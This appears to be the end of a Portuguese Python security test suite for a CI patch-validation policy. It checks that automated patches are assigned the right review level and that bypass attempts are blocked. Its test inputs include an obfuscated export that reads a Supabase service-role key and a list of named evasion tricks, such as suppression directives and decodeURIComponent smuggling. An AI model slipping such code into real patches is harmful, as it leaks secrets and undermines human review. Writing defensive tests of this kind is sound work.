        entrada = next(e for e in pol_wt["nivel1"]["lista"] if e["caminho"] == alvo)
        motivo, exp = G.verificar(texto, entrada.get("retornos_exigidos"))   # A20-04: garantias sempre
        check("A13-01: depois do merge, o arquivo continua na gramática com os mesmos exports", motivo is None and exp == entrada["exportados"], f"{motivo} {exp}")
        check("A13-01: depois do merge, o arquivo não é mais a versão revisada", not C.nivel1_revisado(wt))
        code, r = classifica(patch_em(lambda t: t + "\n// ajuste\n"))
        check("A13-01: na main evoluída, um patch no arquivo do nível 1 é rebaixado ao nível 3 (não falha nem passa no nível 1)",
              code == 0 and r.get("nivel") == 3 and any("diferente do revisado" in m for m in r.get("motivos", [])), str(r)[:200])
        r2 = subprocess.run([*PY_T, "-c", "import sys; sys.path.insert(0, sys.argv[1]); import tempfile; tempfile._nexo_arvores_recuperadas = True\n"
                             "import cenarios as C; print([e for n, _, e in C.legitimos() if 'arquivo da lista do nível 1' in n])", os.path.join(wt, "tests", "seguranca")],
                            capture_output=True, text=True, cwd=wt)
        check("A13-01: na main evoluída, os cenários legítimos do nível 1 esperam o rebaixamento (3) — a suíte não fica vermelha",
              r2.stdout.strip() == "[3, 3]", r2.stdout + r2.stderr[-200:])
        # 2) nova revisão humana: o dono atualiza sha256_revisado (PR do nível 3, com revisão)
        entrada["sha256_revisado"] = hashlib.sha256(texto.encode("utf-8")).hexdigest()
        open(os.path.join(wt, ".github", "ops", "politica.json"), "w", encoding="utf-8").write(json.dumps(pol_wt, ensure_ascii=False, indent=2) + "\n")
        git("commit", "-qam", "nova revisão do nível 1")
        check("A13-01: depois da nova revisão, o arquivo volta a ser a versão revisada", C.nivel1_revisado(wt))
        code, r = classifica(patch_em(lambda t: t.replace("return Math.abs(n) <= max;", "return Math.abs(n) <= max - 0;")))   # A16-05: o operador + saiu da gramática
        check("A13-01: depois da nova revisão, um patch dentro da gramática volta ao nível 1", code == 0 and r.get("nivel") == 1, f"nível {r.get('nivel')}: {r.get('motivos')}")
        code, r = classifica(patch_em(lambda t: t + "\nexport const vaza = 1;\n"))
        check("A13-01: a integridade do patch continua: export novo no arquivo do nível 1 → não passa no nível 1", code != 0 or r.get("nivel", 0) >= 3, str(r)[:200])


def evolucao_nivel1_a14():
    """A14-02 (15ª etapa, alternativa B): uma correção do nível 1 que muda o trecho que os cenários antigos usavam como
    âncora (Math.abs(latitude) <= 90) é integrada → o arquivo é rebaixado ao nível 3 e os cenários do nível 1 continuam
    aplicáveis (por estrutura) esperando 3; revisão inválida ou mudança não revisada não recuperam o nível 1; a nova
    revisão correta (sha256_revisado) recupera o nível 1 com 0 falhas nos cenários; export novo continua bloqueado."""
    print("# 15ª etapa, A14-02: correção do nível 1 que toca a âncora antiga dos cenários")
    import hashlib
    alvo = C.NIVEL1
    ancora_antiga = "Math.abs(latitude) <= 90"
    with C.arvore_temporaria() as wt:
        git = lambda *a: subprocess.run(["git", "-c", "user.name=teste", "-c", "user.email=t@e", "-c", "commit.gpgsign=false", *a], cwd=wt,
                                        capture_output=True, text=True, check=True).stdout
        p = os.path.join(wt, alvo)
        polp = os.path.join(wt, ".github", "ops", "politica.json")
        # roda, no worktree, os cenários do nível 1 do próprio politica_test (cenarios.py do worktree, ROOT = worktree)
        runner = ("import sys, tempfile; sys.path.insert(0, sys.argv[1]); tempfile._nexo_arvores_recuperadas = True\n"
                  "import politica_test as T, cenarios as C\n"
                  "esperado = 1 if C.nivel1_revisado() else 3\n"
                  "for n, f, e in C.legitimos():\n"
                  "    if 'nível 1' in n: T.legitimo(n, f, e)\n"
                  "for n, f, e in C.nivel1_negativos(): T.ataque(n, f, e)\n"
                  "print('RESULTADO', T.passed, T.failed, esperado)\n")

        def cenarios_n1():
            r = subprocess.run([*PY_T, "-c", runner, os.path.join(wt, "tests", "seguranca")], cwd=wt, capture_output=True, text=True, timeout=900)
            fim = [l for l in r.stdout.splitlines() if l.startswith("RESULTADO")]
            ok, falhas, esp = (int(x) for x in fim[-1].split()[1:]) if fim else (0, -1, 0)
            ruins = [l.strip()[:220] for l in r.stdout.splitlines() if l.lstrip().startswith(("✗", "ℹ"))]
            return ok, falhas, esp, ("cenário suspenso" in r.stdout), " | ".join(ruins) or (r.stdout[-200:] + r.stderr[-300:])

        def nivel_de(muda):
            orig = open(p, encoding="utf-8").read()
            open(p, "w", encoding="utf-8").write(muda(orig))
            d = git("diff", "--no-ext-diff", "--no-textconv", "--binary")
            open(p, "w", encoding="utf-8").write(orig)
            arq, out = tempfile.mktemp(suffix=".diff"), tempfile.mktemp(suffix=".json")
            open(arq, "w").write(d)
            r = subprocess.run([*PY_T, os.path.join(wt, ".github", "ops", "validate_patch.py"), arq, out], cwd=wt, capture_output=True, text=True)
            return r.returncode, (json.load(open(out)) if os.path.exists(out) else {})

        def revisar(texto_hash, exigidos=None):
            pol = json.load(open(polp))
            e = next(x for x in pol["nivel1"]["lista"] if x["caminho"] == alvo)
            e["sha256_revisado"] = hashlib.sha256(texto_hash.encode("utf-8")).hexdigest()
            if exigidos is not None:   # A15-03: a revisão humana também confirma as garantias funcionais do arquivo novo
                e["retornos_exigidos"] = exigidos
            open(polp, "w", encoding="utf-8").write(json.dumps(pol, ensure_ascii=False, indent=2) + "\n")
            git("commit", "-qam", "revisão do nível 1")

        atual = open(p, encoding="utf-8").read()
        if ancora_antiga not in atual:
            print(f"  (não executado: {ancora_antiga!r} já não está em {alvo})")
            return
        # 1) correção do nível 1 integrada que remove a âncora antiga
        corrigido = atual.replace(ancora_antiga, "Math.abs(latitude) < 90.5", 1)
        open(p, "w", encoding="utf-8").write(corrigido)
        git("commit", "-qam", "correção do nível 1 que toca a âncora antiga")
        check("A14-02: a âncora literal antiga dos cenários não existe mais no arquivo corrigido", ancora_antiga not in open(p, encoding="utf-8").read())
        check("A14-02: depois da correção, o arquivo não é a versão revisada", not C.nivel1_revisado(wt))
        code, r = nivel_de(lambda t: t + "\n// ajuste\n")
        check("A14-02: patch no arquivo corrigido e não revisado → nível 3", code == 0 and r.get("nivel") == 3, str(r)[:160])
        ok, falhas, esp, susp, log = cenarios_n1()
        check("A14-02: cenários do nível 1 aplicáveis por estrutura no arquivo corrigido (esperam 3), 0 falhas, nenhum suspenso",
              falhas == 0 and ok > 0 and esp == 3 and not susp, f"{ok} ok, {falhas} falhas; {log}")
        # 2) revisão inválida (hash de um texto que não é o do arquivo) não recupera
        revisar(atual + "\n// texto que não é o do arquivo\n")
        check("A14-02: revisão inválida (hash de outro texto) → o arquivo continua não revisado", not C.nivel1_revisado(wt))
        code, r = nivel_de(lambda t: t + "\n// ajuste\n")
        check("A14-02: com a revisão inválida, patch no arquivo continua no nível 3", code == 0 and r.get("nivel") == 3, str(r)[:160])
        # 3) revisão correta + cenários (já estruturais) → nível 1, 0 falhas
        texto = politica.normalizar_texto(open(p, encoding="utf-8").read())
        pol_atual = json.load(open(polp))
        exig = [x.replace(ancora_antiga, "Math.abs(latitude) < 90.5") for x in
                next(e for e in pol_atual["nivel1"]["lista"] if e["caminho"] == alvo).get("retornos_exigidos", [])]
        revisar(texto, exig)
        check("A14-02: depois da nova revisão correta, o arquivo é a versão revisada", C.nivel1_revisado(wt))
        ok, falhas, esp, susp, log = cenarios_n1()
        check("A14-02: depois da revisão, cenários do nível 1 com 0 falhas e esperando 1 (nenhum suspenso, nenhuma âncora ausente)",
              falhas == 0 and ok > 0 and esp == 1 and not susp, f"{ok} ok, {falhas} falhas; {log}")
        code, r = nivel_de(lambda t: t + "\nexport const vaza = 1;\n")
        check("A14-02: export novo continua bloqueado depois da revisão", code != 0 or r.get("nivel", 0) >= 3, str(r)[:160])
        # 4) mudança posterior sem revisão (integrada direto) não herda a revisão
        open(p, "w", encoding="utf-8").write(open(p, encoding="utf-8").read().replace("Math.abs(latitude) < 90.5", "Math.abs(latitude) < 90.25", 1))
        git("commit", "-qam", "mudança não revisada")
        check("A14-02: mudança não revisada depois da revisão → arquivo volta a não ser o revisado", not C.nivel1_revisado(wt))
        code, r = nivel_de(lambda t: t + "\n// ajuste\n")
        check("A14-02: mudança não revisada não recupera o nível 1 (patch no nível 3)", code == 0 and r.get("nivel") == 3, str(r)[:160])


# A22-02 (23ª etapa): os 20 cenários que desativacao_nivel1() precisa executar no worktree com a lista vazia, pelo nome.
DESATIVACAO_LEGITIMOS = (
    "ajuste em arquivo da lista do nível 1 (geo.ts)",
    "busca com texto literal depois do trecho revisado (nível 1)",
    "índice numérico e comentário comum depois do trecho revisado (nível 1)",
    "constante de dado no topo do arquivo do nível 1 (A17-02: dado literal)",
    "arquivo da lista do nível 1 com função auxiliar local (dentro da gramática)",
    "texto em componente visual (fora da lista do nível 1)",
)
DESATIVACAO_ATAQUES = (
    "N1.19a decodeURIComponent de listas + includes em for (ataque A20-01, 88,7 s)",
    "N1.19a2 o mesmo ataque sem as diretivas @ts-expect-error (a regra estrutural recusa sozinha)",
    "N1.19b listas aninhadas convertidas em texto por Number, sem decodeURIComponent nem diretiva",
    "N1.19c for sobre o próprio texto com includes",
    "N1.19d busca com argumento que não é texto literal",
    "N1.19e função auxiliar com 100 includes chamada 350 vezes (orçamento por chamada)",
    "N1.19f decodeURIComponent fora do trecho revisado",
    "N1.19g @ts-expect-error para compilar uma conversão",
    "N1.19h @ts-ignore em comentário de bloco",
    "N1.19i @TS-NOCHECK em maiúsculas, sem espaço",
    "N1.19j eslint-disable",
    "N1.19k diretiva de três barras",
    "N1.19l parâmetro com tipo de lista em função auxiliar",
    "N1.19m trecho revisado duplicado (A20-02)",
)
DESATIVACAO_ESPERADOS = tuple(("legitimo", n) for n in DESATIVACAO_LEGITIMOS) + tuple(("ataque", n) for n in DESATIVACAO_ATAQUES)


def conferir_execucao(resultados):
    """A22-02: compara os cenários executados (RESULTADOS do runner) com DESATIVACAO_ESPERADOS como multiconjunto de
    (tipo, nome). Devolve a lista de problemas: esperado ausente, executado a mais (substituto, nome alterado ou
    duplicado para compensar) ou executado sem sucesso. Lista vazia = composição exata."""
    from collections import Counter
    vistos, problemas = Counter(), []
    for r in resultados:
        tipo = "legitimo" if "legitimo" in r else "ataque" if "ataque" in r else "?"
        nome = r.get(tipo, "?")
        vistos[(tipo, nome)] += 1
        if not r.get("aceito" if tipo == "legitimo" else "bloqueado"):
            problemas.append(f"sem sucesso: {tipo} {nome}")
    esperado = Counter(DESATIVACAO_ESPERADOS)
    for k in sorted(esperado - vistos):
        problemas.append(f"ausente: {k[0]} {k[1]}")
    for k in sorted(vistos - esperado):
        problemas.append(f"a mais: {k[0]} {k[1]} ({vistos[k]}x)")
    return problemas


def conferir_execucao_mutacoes():
    """A22-02: mutações da lista de executados — cada uma precisa ser detectada por conferir_execucao."""
    print("# 23ª etapa, A22-02: mutações da composição do teste de desativação")
    base = [{"legitimo": n, "aceito": True} for n in DESATIVACAO_LEGITIMOS] + [{"ataque": n, "bloqueado": True} for n in DESATIVACAO_ATAQUES]
    check("A22-02: a composição exata não tem problemas", conferir_execucao(base) == [])
    mut = {
        "um ataque ausente": base[:-1],
        "um legítimo ausente": base[1:],
        "um ataque substituído por outro": base[:-1] + [{"ataque": "N1.18a função auxiliar com 12 regex chamada 1600 vezes (ataque A19-01)", "bloqueado": True}],
        "nome de um ataque alterado": base[:-1] + [{"ataque": DESATIVACAO_ATAQUES[-1] + " ", "bloqueado": True}],
        "legítimo ausente compensado por ataque duplicado (total 20)": base[1:] + [base[-1]],
        "ataque ausente compensado por legítimo duplicado (total 20)": base[:-1] + [base[0]],
        "legítimo contado como ataque (tipo trocado)": [{"ataque": DESATIVACAO_LEGITIMOS[0], "bloqueado": True}] + base[1:],
        "um cenário executado sem sucesso": base[:-1] + [{"ataque": DESATIVACAO_ATAQUES[-1], "bloqueado": False}],
        "um cenário a mais": base + [{"legitimo": "outro legítimo qualquer", "aceito": True}],
        "lista vazia": [],
    }
    for nome, lista in mut.items():
        check(f"A22-02: mutação detectada — {nome}", conferir_execucao(lista) != [], str(len(lista)) + " executados")


def desativacao_nivel1():
    """21ª etapa (critério de saída da 20ª auditoria): desativação temporária do nível 1 esvaziando nivel1.lista. Num
    worktree, com a lista vazia: nenhum patch no arquivo do nível 1 fica no nível 1 (todos vão ao nível 3, revisão
    humana), os cenários do nível 1 continuam com 0 falhas esperando 3, o nível 3 e o nível 2 de outros arquivos não
    mudam, e a reativação (a entrada revisada de volta, por PR do nível 3) devolve o nível 1."""
    print("# 21ª etapa: desativação do nível 1 (nivel1.lista vazia) e reativação")
    alvo = C.NIVEL1
    with C.arvore_temporaria() as wt:
        git = lambda *a: subprocess.run(["git", "-c", "user.name=teste", "-c", "user.email=t@e", "-c", "commit.gpgsign=false", *a], cwd=wt,
                                        capture_output=True, text=True, check=True).stdout
        polp = os.path.join(wt, ".github", "ops", "politica.json")
        original = open(polp, encoding="utf-8").read()

        def nivel_de(rel, muda):
            p = os.path.join(wt, rel)
            orig = open(p, encoding="utf-8").read()
            open(p, "w", encoding="utf-8").write(muda(orig))
            d = git("diff", "--no-ext-diff", "--no-textconv", "--binary")
            open(p, "w", encoding="utf-8").write(orig)
            arq, out = tempfile.mktemp(suffix=".diff"), tempfile.mktemp(suffix=".json")
            open(arq, "w").write(d)
            r = subprocess.run([*PY_T, os.path.join(wt, ".github", "ops", "validate_patch.py"), arq, out], cwd=wt, capture_output=True, text=True)
            return r.returncode, (json.load(open(out)) if os.path.exists(out) else {"erro": r.stderr[-200:]})

        ajuste = lambda t: t.replace("\n  return null;\n}", "\n  const ajuste = 0;\n  return null;\n}", 1) if t.endswith("  return null;\n}\n") else t + "\n// ajuste\n"
        code, r = nivel_de(alvo, ajuste)
        check("desativação: com o nível 1 ativo, o ajuste legítimo em geo.ts fica no nível 1 (estado de partida)", code == 0 and r.get("nivel") == (1 if C.nivel1_revisado(wt) else 3), str(r)[:160])
        pol = json.loads(original)
        pol["nivel1"]["lista"] = []
        open(polp, "w", encoding="utf-8").write(json.dumps(pol, ensure_ascii=False, indent=2) + "\n")
        git("commit", "-qam", "nível 1 desativado (lista vazia)")
        check("desativação: com a lista vazia, nada é considerado versão revisada", not C.nivel1_revisado(wt))
        for nome, muda in (("ajuste legítimo", ajuste), ("comentário", lambda t: t + "\n// observação\n"),
                           ("função auxiliar dentro da gramática", lambda t: t + "\nfunction dentro(n: number, max: number): boolean {\n  return Math.abs(n) <= max;\n}\n"),
                           ("ataque A20-01 sem diretivas", lambda t: t.replace("\n  return null;\n}", "\n" + "\n".join(
                               l for l in C._ATAQUE_A20["trecho"].rstrip("\n").split("\n") if "@ts-" not in l) + "\n  return null;\n}", 1))):
            code, r = nivel_de(alvo, muda)
            check(f"desativação: {nome} em geo.ts → nível 3, nunca 1", code == 0 and r.get("nivel") == 3
                  and any("nível 1" in m for m in r.get("motivos", [])), f"nível {r.get('nivel')}: {str(r.get('motivos'))[:160]}")
        code, r = nivel_de(C.COMPONENTE, lambda t: t + "\n// texto de ajuda revisado\n")
        check("desativação: o nível 2 de outros arquivos não muda", code == 0 and r.get("nivel") == 2, str(r)[:160])
        code, r = nivel_de(C.COMPONENTE, lambda t: t + '\nexport const k = () => process.env["SUPABASE_" + "SERVICE_" + "ROLE_KEY"];\n')
        check("desativação: o nível 3 de outros arquivos não muda", code != 0 or r.get("nivel") == 3, str(r)[:160])
        # Ajuste da 21ª etapa (tempo da CI): no worktree com a lista vazia rodam os legítimos do nível 1 e TODOS os
        # ataques N1.19 (a regra nova); os 76 cenários completos do nível 1 já rodam, com o nível 1 ativo, no bloco
        # principal deste mesmo teste e em evolucao_nivel1_a13/a14
        runner = ("import sys, tempfile; sys.path.insert(0, sys.argv[1]); tempfile._nexo_arvores_recuperadas = True\n"
                  "import politica_test as T, cenarios as C\n"
                  "leg = [x for x in C.legitimos() if 'nível 1' in x[0]]\n"
                  "neg = [x for x in C.nivel1_negativos() if x[0].startswith('N1.19')]\n"
                  "for n, f, e in leg: T.legitimo(n, f, e)\n"
                  "for n, f, e in neg: T.ataque(n, f, e)\n"
                  "print('RESULTADO', T.passed, T.failed, 1 if C.nivel1_revisado() else 3, len(leg), len(neg))\n"
                  "import json; print('EXECUTADOS', json.dumps(T.RESULTADOS, ensure_ascii=False))\n")
        rr = subprocess.run([*PY_T, "-c", runner, os.path.join(wt, "tests", "seguranca")], cwd=wt, capture_output=True, text=True, timeout=900)
        fim = [l for l in rr.stdout.splitlines() if l.startswith("RESULTADO")]
        ok, falhas, esp, n_leg, n_neg = (int(x) for x in fim[-1].split()[1:]) if fim else (0, -1, 0, 0, 0)
        n19 = len([n for n, _f, _e in C.nivel1_negativos() if n.startswith("N1.19")])
        nleg_local = len([n for n, _f, _e in C.legitimos() if "nível 1" in n])   # A21-04: exatamente 6 legítimos
        ruins = " | ".join(l.strip()[:200] for l in rr.stdout.splitlines() if l.lstrip().startswith(("✗", "ℹ")))
        # A22-02 (23ª etapa): além da contagem, a COMPOSIÇÃO — cada um dos 20 cenários esperados, pelo nome, executado
        # exatamente uma vez e com sucesso (lista explícita DESATIVACAO_ESPERADOS; ver conferir_execucao)
        execs = [l[len("EXECUTADOS "):] for l in rr.stdout.splitlines() if l.startswith("EXECUTADOS ")]
        problemas = conferir_execucao(json.loads(execs[-1]) if execs else [])
        check("desativação: os 20 cenários esperados, pelo nome, cada um executado uma vez e com sucesso (A22-02)", not problemas, "; ".join(problemas)[:400])
        check("desativação: a lista explícita de cenários é a mesma dos cenários atuais (6 legítimos do nível 1 e 14 N1.19)",
              sorted(n for _tipo, n in DESATIVACAO_ESPERADOS) == sorted([n for n, _f, _e in C.legitimos() if "nível 1" in n] + [n for n, _f, _e in C.nivel1_negativos() if n.startswith("N1.19")]))
        check("desativação: legítimos do nível 1 e todos os ataques N1.19a–m com 0 falhas, esperando 3",
              falhas == 0 and esp == 3 and n_leg == nleg_local == 6 and n_neg == n19 == 14 and ok == n_leg + n_neg and "suspenso" not in rr.stdout,
              f"{ok} ok ({n_leg} legítimos, {n_neg} N1.19), {falhas} falhas; {ruins or rr.stderr[-300:]}")
        # reativação: a entrada revisada volta (PR do nível 3, com revisão humana)
        open(polp, "w", encoding="utf-8").write(original)
        git("commit", "-qam", "nível 1 reativado (entrada revisada restaurada)")
        code, r = nivel_de(alvo, ajuste)
        check("reativação: com a entrada revisada de volta, o ajuste legítimo volta ao nível 1", code == 0 and r.get("nivel") == (1 if C.nivel1_revisado(wt) else 3), str(r)[:160])


# A21-05 (22ª etapa): quantidade e sha256 dos BYTES exatos dos casos compartilhados da gramática, fixados aqui e em
# guardioes.test.ts. Para aprovar casos novos: mudar o arquivo, revisar e atualizar as constantes dos dois testes no
# mesmo commit (nunca acrescentar ou tirar casos só para o hash coincidir).
CORPUS_GRAMATICA = (("casos-gramatica.json", 298, "a01ef000a494e22122a54502fea0d1e5dba3d041a2edfc6aca5cf42da19dad7c"),
                    ("casos-gramatica-a21.json", 254, "343993b7cfc95fe7dcc0f3bb9cace1e4545ffc56d9e673e1ec6fdd5d57144795"))
# Histórico de casos-gramatica-a21.json: 37 casos, daf8d480e67ef57549e71b12594419fc12a162218869bffdc6884a3d04be438a (22ª etapa,
# 8dee848); 59 casos, c6b4f4749b2a3a8fc3a0e490990a4306b008b94ff784423125dbdd530e50a47e (23ª etapa, 12931f2, +22 A22-01);
# 90 casos, 751b4a49b7f5432a820f3eefcddfd787918a50f49a2a80930e5fedb81cc10877 (24ª etapa, 18c1356, +31 A23-01);
# 134 casos, 74537b74a569468ec7f174280d085de3b673aaaedcc282b592d6f943a4cbf575 (25ª etapa, 2bd5881, +44 A24-01 a A24-03);
# 184 casos, 7d065e641b42a4f8e461b416aeb457472477ae589bbd9d36c6c8939eb44ad064 (26ª etapa, db18991, +50 A25-01);
# 254 casos na 27ª etapa (+70 A26-OBS-01).


def corpus_gramatica():
    import hashlib
    import gramatica_nivel1 as G
    print("# 22ª etapa, A21-05/A21-03: corpus da gramática fixado e argumento omitido")
    for arq, qtd, sha in CORPUS_GRAMATICA:
        b = open(os.path.join(ROOT, "tests", "seguranca", arq), "rb").read()
        casos = json.loads(b.decode("utf-8"))["casos"]
        check(f"A21-05: {arq} com sha256 dos bytes fixado", hashlib.sha256(b).hexdigest() == sha, hashlib.sha256(b).hexdigest())
        check(f"A21-05: {arq} com exatamente {qtd} casos", len(casos) == qtd, str(len(casos)))
    a21 = json.load(open(os.path.join(ROOT, "tests", "seguranca", "casos-gramatica-a21.json"), encoding="utf-8"))["casos"]
    erros = [c["nome"] for c in a21 if (G.verificar(c["texto"], c["exigidos"])[0] is None) != c["aceita"]]
    check("A21-01/A21-02/A21-03: casos A21 com o resultado esperado (Python)", not erros, "; ".join(erros)[:300])
    check("A21-03: argumento omitido = lista vazia = None (garantias aplicadas)",
          all(G.verificar(c["texto"]) == G.verificar(c["texto"], []) == G.verificar(c["texto"], None) for c in a21))


# A18-01/A18-02 (19ª etapa): o corpus é gerado no próprio teste (sementes 18 e 19, alfabetos fixos em regex_v8.py);
# o tamanho e o hash ficam registrados aqui para que ninguém reduza os casos sem que o teste perceba
CORPUS_V8_CASOS = 39540
CORPUS_V8_SHA256 = "4f246e9f1890c7a7e674baa8c71f673dd5d1cadf3cc96d61b76c8c6f46709bf5"


def diferencial_v8():
    """A18-01/A18-02 (19ª etapa): regressão diferencial permanente das classes de expressão regular contra o V8 do
    node do projeto (regex_v8.py): Python, TypeScript e V8 sobre o mesmo corpus determinístico. Sem node ou sem tsx,
    o teste FALHA (não é pulado)."""
    print("# 19ª etapa, A18-01/A18-02: classes de expressão regular — Python × TypeScript × V8")
    import regex_v8
    import gramatica_nivel1
    rel = regex_v8.rodar()
    check("A18: o lado TypeScript/V8 rodou (node e tsx do projeto, dentro do tempo)", rel["erro"] is None, str(rel["erro"]))
    check(f"A18: corpus determinístico com {CORPUS_V8_CASOS} casos e o hash registrado (semente fixa; nenhum caso removido)",
          rel["casos"] == CORPUS_V8_CASOS and rel["sha256_corpus"] == CORPUS_V8_SHA256, f"{rel['casos']} {rel['sha256_corpus']}")
    check("A18: os casos mínimos dos achados (A17-01, A18-01, A18-02) estão no corpus", all(any(c == r for c, _f in regex_v8.corpus()) for r in regex_v8.REGRESSOES))
    tipos = {}
    for d in rel["divergencias"]:
        tipos[d["tipo"]] = tipos.get(d["tipo"], 0) + 1
    check(f"A18: nenhuma divergência Python × TypeScript × V8 ({rel['aceitos']} classes aceitas pelo modelo; node {rel.get('node')}, V8 {rel.get('v8')})",
          not rel["divergencias"] and rel["aceitos"] > 1000, f"{tipos} {json.dumps(rel['divergencias'][:3], ensure_ascii=False)}")
    for classe in ("[\\--z]", "[!-\\/]", "[\\]-a]", "[a-\\$]", "[]", "[^]"):
        check(f"A18: {classe} é recusada pelo modelo (não é reinterpretada)", gramatica_nivel1.modelo_classe(classe)[0] is not None)


def arvores_a12():
    """A12-11: worktrees de testes interrompidos (SIGKILL na criação, no uso e na remoção) são recuperados com
    segurança; os de processo vivo, de nome alheio e com vínculo incoerente não são tocados."""
    print("# 13ª etapa, A12-11: worktrees de testes interrompidos")
    base = tempfile.mkdtemp(prefix="a1211-")
    cod = ("import sys, os, signal, shutil, tempfile, time\ntempfile._nexo_arvores_recuperadas = True\ntempfile._nexo_pasta = sys.argv[3]\n"
           "sys.path.insert(0, sys.argv[1]); import cenarios as C\nmodo = sys.argv[2]\n"
           "wt = os.path.join(sys.argv[3], f'wt-{os.getpid()}-{C.inicio_do_processo(os.getpid())}-{os.urandom(4).hex()}')\n"
           "C.sh('git', 'worktree', 'add', '--detach', '-q', wt, 'HEAD', cwd=C.ROOT)\n"
           # o estado que um "git worktree add" interrompido deixa: registro travado com o motivo "initializing"
           "if modo == 'criacao': C.sh('git', 'worktree', 'lock', '--reason', 'initializing', wt, cwd=C.ROOT)\n"
           "if modo == 'remocao': shutil.rmtree(os.path.join(wt, 'src'))\n"
           "print(os.path.basename(wt), flush=True)\n"
           "if modo == 'vivo': time.sleep(120)\nos.kill(os.getpid(), signal.SIGKILL)\n")
    seg = os.path.join(ROOT, "tests", "seguranca")
    nomes, vivo = {}, None
    adm = os.path.join(C._git_comum(ROOT), "worktrees")
    extras = []
    try:
        for modo in ("criacao", "uso", "remocao"):
            p = subprocess.Popen([*PY_T, "-c", cod, seg, modo, base], stdout=subprocess.PIPE, text=True)
            nomes[modo] = p.stdout.readline().strip()
            p.wait(60)
            check(f"A12-11: reprodução — processo morto com SIGKILL durante {modo} deixa o registro do worktree", p.returncode == -9 and os.path.isdir(os.path.join(adm, nomes[modo])))
        check("A12-11: reprodução — o registro interrompido na criação fica travado e o 'git worktree prune' não o remove",
              os.path.isfile(os.path.join(adm, nomes["criacao"], "locked")) and nomes["criacao"] not in sh("git", "worktree", "prune", "-n", "-v", cwd=ROOT))
        vivo = subprocess.Popen([*PY_T, "-c", cod, seg, "vivo", base], stdout=subprocess.PIPE, text=True)
        nomes["vivo"] = vivo.stdout.readline().strip()
        alheio = os.path.join(base, "arvore-de-uma-pessoa")
        sh("git", "worktree", "add", "--detach", "-q", alheio, "HEAD", cwd=ROOT)
        extras.append(alheio)
        inicio1 = C.inicio_do_processo(1)
        reaproveitado = os.path.join(base, f"wt-1-{inicio1 + 1}-{os.urandom(4).hex()}")
        sh("git", "worktree", "add", "--detach", "-q", reaproveitado, "HEAD", cwd=ROOT)
        incoerente = os.path.join(base, f"wt-999999-1-{os.urandom(4).hex()}")
        sh("git", "worktree", "add", "--detach", "-q", incoerente, "HEAD", cwd=ROOT)
        extras.append(incoerente)
        gd = os.path.join(adm, os.path.basename(incoerente), "gitdir")
        original_gd = open(gd).read()
        open(gd, "w").write(os.path.join(base, "outra-pasta", ".git") + "\n")
        removidos, mantidos = C.recuperar_arvores()
        motivos = dict(mantidos)
        for modo in ("criacao", "uso", "remocao"):
            n = nomes[modo]
            check(f"A12-11: interrompido na {modo} → registro e pasta removidos", n in removidos and not os.path.exists(os.path.join(adm, n)) and not os.path.exists(os.path.join(base, n)),
                  str(motivos.get(n)))
        check("A12-11: PID reaproveitado (vivo, outro início) → dono morto, removido", os.path.basename(reaproveitado) in removidos and not os.path.exists(reaproveitado))
        check("A12-11: worktree de processo vivo → mantido, e continua utilizável", "vivo" in motivos.get(nomes["vivo"], "") and os.path.isdir(os.path.join(base, nomes["vivo"], "src")),
              str(motivos.get(nomes["vivo"])))
        check("A12-11: worktree de nome alheio → não tocado", os.path.isdir(os.path.join(alheio, "src")) and os.path.basename(alheio) not in removidos)
        check("A12-11: registro que aponta outra pasta → mantido (vínculo incoerente)", os.path.basename(incoerente) in motivos and os.path.isdir(os.path.join(incoerente, "src")),
              str(motivos.get(os.path.basename(incoerente))))
        r2, _ = C.recuperar_arvores()
        check("A12-11: idempotente — segunda passada não remove nada", r2 == [], str(r2))
        open(gd, "w").write(original_gd)
        sh("git", "worktree", "list", cwd=ROOT)
        check("A12-11: o repositório continua utilizável depois da recuperação (git status)", subprocess.run(["git", "status", "--porcelain"], cwd=ROOT, capture_output=True).returncode == 0)
    finally:
        if vivo:
            vivo.kill()
            vivo.wait(30)
        for e in extras:
            subprocess.run(["git", "worktree", "remove", "--force", "--force", e], cwd=ROOT, capture_output=True)
        C.recuperar_arvores()
        shutil.rmtree(base, ignore_errors=True)


def guardioes_trocados_validar():
    """Roda as duas primeiras linhas do passo real do job 'validar' (repor e conferir os guardiões)."""
    script = _passo("ops-autofix.yml", lambda s: s.get("name") == "Testes guardiões da main")
    linhas = [l for l in script.splitlines() if l.startswith("git ")][:2]
    head = sh("git", "rev-parse", "HEAD", cwd=ROOT).strip()
    with C.arvore_temporaria() as wt:
        alvo = os.path.join(wt, "tests", "seguranca", "guardioes.test.ts")
        original = open(alvo).read()
        open(alvo, "w").write("// trocado\n")
        open(os.path.join(wt, ".github", "ops", "politica.json"), "w").write("{}")
        sh("git", "add", "-A", cwd=wt)  # como o "git apply --index" do job
        r = subprocess.run(["bash", "-c", "\n".join(l.replace("${{ github.sha }}", head) for l in linhas)], cwd=wt, capture_output=True, text=True)
        check("validar: guardião e política adulterados voltam à versão da main antes de rodar",
              r.returncode == 0 and open(alvo).read() == original and json.load(open(os.path.join(wt, ".github", "ops", "politica.json"))) == politica.carregar(),
              (r.stdout + r.stderr).strip()[-120:])


def test_politica_e_ataques():
    assert run_all() == 0


if __name__ == "__main__":
    sys.exit(1 if run_all(sys.argv[1] if len(sys.argv) > 1 else None) else 0)
